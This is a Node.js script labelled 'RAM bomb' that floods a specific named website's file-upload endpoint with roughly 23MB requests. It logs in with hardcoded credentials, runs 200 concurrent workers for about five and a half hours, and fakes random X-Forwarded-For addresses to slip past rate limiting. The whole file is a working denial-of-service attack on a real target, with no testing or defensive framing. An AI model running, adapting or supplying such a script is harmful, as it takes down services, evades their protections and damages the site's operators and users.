#!/usr/bin/env node
// RAM bomb: POST /api/me/contributions 2x10MB files + 3MB pad -> multer memoryStorage (~23MB/request)
// usage: node fill.mjs [-c conc] [-z dur]
import https from 'node:https';
import crypto from 'node:crypto';

const args = process.argv.slice(2);
let conc = 200;
let dur = 19800;
for (let i = 0; i < args.length; i++) {
  if (args[i] === '-c') conc = parseInt(args[++i], 10);
  else if (args[i] === '-z') dur = parseInt(args[++i], 10);
}

const EMAIL = 'hafidzserang3@bx.id';
const PASS = 'SerangDong2026!!';
const CASE = '88620f78-583e-4c69-b4ad-b7c423da0b27';
let token = '';
let cookie = '';

function login() {
  return new Promise((resolve) => {
    const body = JSON.stringify({ email: EMAIL, password: PASS });
    const req = https.request({
      host: 'sampaimana.hallojanu.me', path: '/api/auth/login', method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body), 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36' },
    }, (res) => {
      let data = '';
      res.on('data', (c) => { data += c; });
      res.on('end', () => {
        try { const d = JSON.parse(data); if (d.data && d.data.accessToken) token = d.data.accessToken; } catch {}
        const sc = res.headers['set-cookie'];
        if (sc) cookie = sc.map((c) => c.split(';')[0]).join('; ');
        resolve();
      });
    });
    req.on('error', () => resolve());
    req.write(body); req.end();
  });
}

function randIP() {
  return `${1 + (Math.random() * 223 | 0)}.${Math.random() * 256 | 0}.${Math.random() * 256 | 0}.${1 + (Math.random() * 254 | 0)}`;
}

function upload() {
  return new Promise((resolve) => {
    const bd = '----bx' + crypto.randomBytes(16).toString('hex');
    const parts = [];
    parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="caseId"\r\n\r\n${CASE}\r\n`));
    parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="description"\r\n\r\n${'x'.repeat(40)}\r\n`));
    // 2 files x 10MB (each <= multer 10MB/file limit)
    for (let i = 0; i < 2; i++) {
      const f = Buffer.alloc(10 * 1024 * 1024);
      f.write('\xff\xd8\xff\xe0', 0, 'binary');
      crypto.randomFillSync(f, 4, f.length - 4);
      parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="proofFiles"; filename="p${i}.jpg"\r\nContent-Type: image/jpeg\r\n\r\n`));
      parts.push(f);
      parts.push(Buffer.from('\r\n'));
    }
    // 3MB ignored pad field -> total body ~23MB (under ~24MB edge limit)
    const pad = Buffer.alloc(3 * 1024 * 1024, 0x78);
    parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="extra"\r\n\r\n`));
    parts.push(pad);
    parts.push(Buffer.from('\r\n'));
    parts.push(Buffer.from(`--${bd}--\r\n`));
    const body = Buffer.concat(parts);
    const req = https.request({
      host: 'sampaimana.hallojanu.me', path: '/api/me/contributions', method: 'POST',
      headers: {
        'Authorization': `Bearer ${token}`,
        ...(cookie ? { Cookie: cookie } : {}),
        'Content-Type': `multipart/form-data; boundary=${bd}`,
        'Content-Length': body.length,
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36',
        'X-Forwarded-For': randIP(),
        Connection: 'close',
      },
    }, (res) => {
      res.on('data', () => {});
      res.on('end', () => resolve());
    });
    req.on('error', () => resolve());
    req.write(body); req.end();
  });
}

let ok = 0, err = 0, rl = 0;
const deadline = Date.now() + dur * 1000;

async function worker() {
  while (Date.now() < deadline) {
    const code = await new Promise((resolve) => {
      const bd = '----bx' + crypto.randomBytes(16).toString('hex');
      const parts = [];
      parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="caseId"\r\n\r\n${CASE}\r\n`));
      parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="description"\r\n\r\n${'x'.repeat(40)}\r\n`));
      for (let i = 0; i < 2; i++) {
        const f = Buffer.alloc(10 * 1024 * 1024);
        f.write('\xff\xd8\xff\xe0', 0, 'binary');
        crypto.randomFillSync(f, 4, f.length - 4);
        parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="proofFiles"; filename="p${i}.jpg"\r\nContent-Type: image/jpeg\r\n\r\n`));
        parts.push(f); parts.push(Buffer.from('\r\n'));
      }
      const pad = Buffer.alloc(3 * 1024 * 1024, 0x78);
      parts.push(Buffer.from(`--${bd}\r\nContent-Disposition: form-data; name="extra"\r\n\r\n`));
      parts.push(pad); parts.push(Buffer.from('\r\n'));
      parts.push(Buffer.from(`--${bd}--\r\n`));
      const body = Buffer.concat(parts);
      const req = https.request({
        host: 'sampaimana.hallojanu.me', path: '/api/me/contributions', method: 'POST',
        headers: {
          'Authorization': `Bearer ${token}`,
          ...(cookie ? { Cookie: cookie } : {}),
          'Content-Type': `multipart/form-data; boundary=${bd}`,
          'Content-Length': body.length,
          'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36',
          'X-Forwarded-For': randIP(),
          Connection: 'close',
        },
      }, (res) => {
        res.on('data', () => {});
        res.on('end', () => {
          if (res.statusCode === 429) { rl++; ok++; } else { ok++; }
          resolve();
        });
      });
      req.on('error', () => { err++; resolve(); });
      req.write(body); req.end();
    });
  }
}

console.log(`fill conc=${conc} dur=${dur}s path=/api/me/contributions 2x10MB+3MBpad`);
await login();
setInterval(login, 240000).unref();
const ws = [];
for (let i = 0; i < conc; i++) ws.push(worker());
await Promise.allSettled(ws);
console.log(`done ok=${ok} err=${err} rl=${rl}`);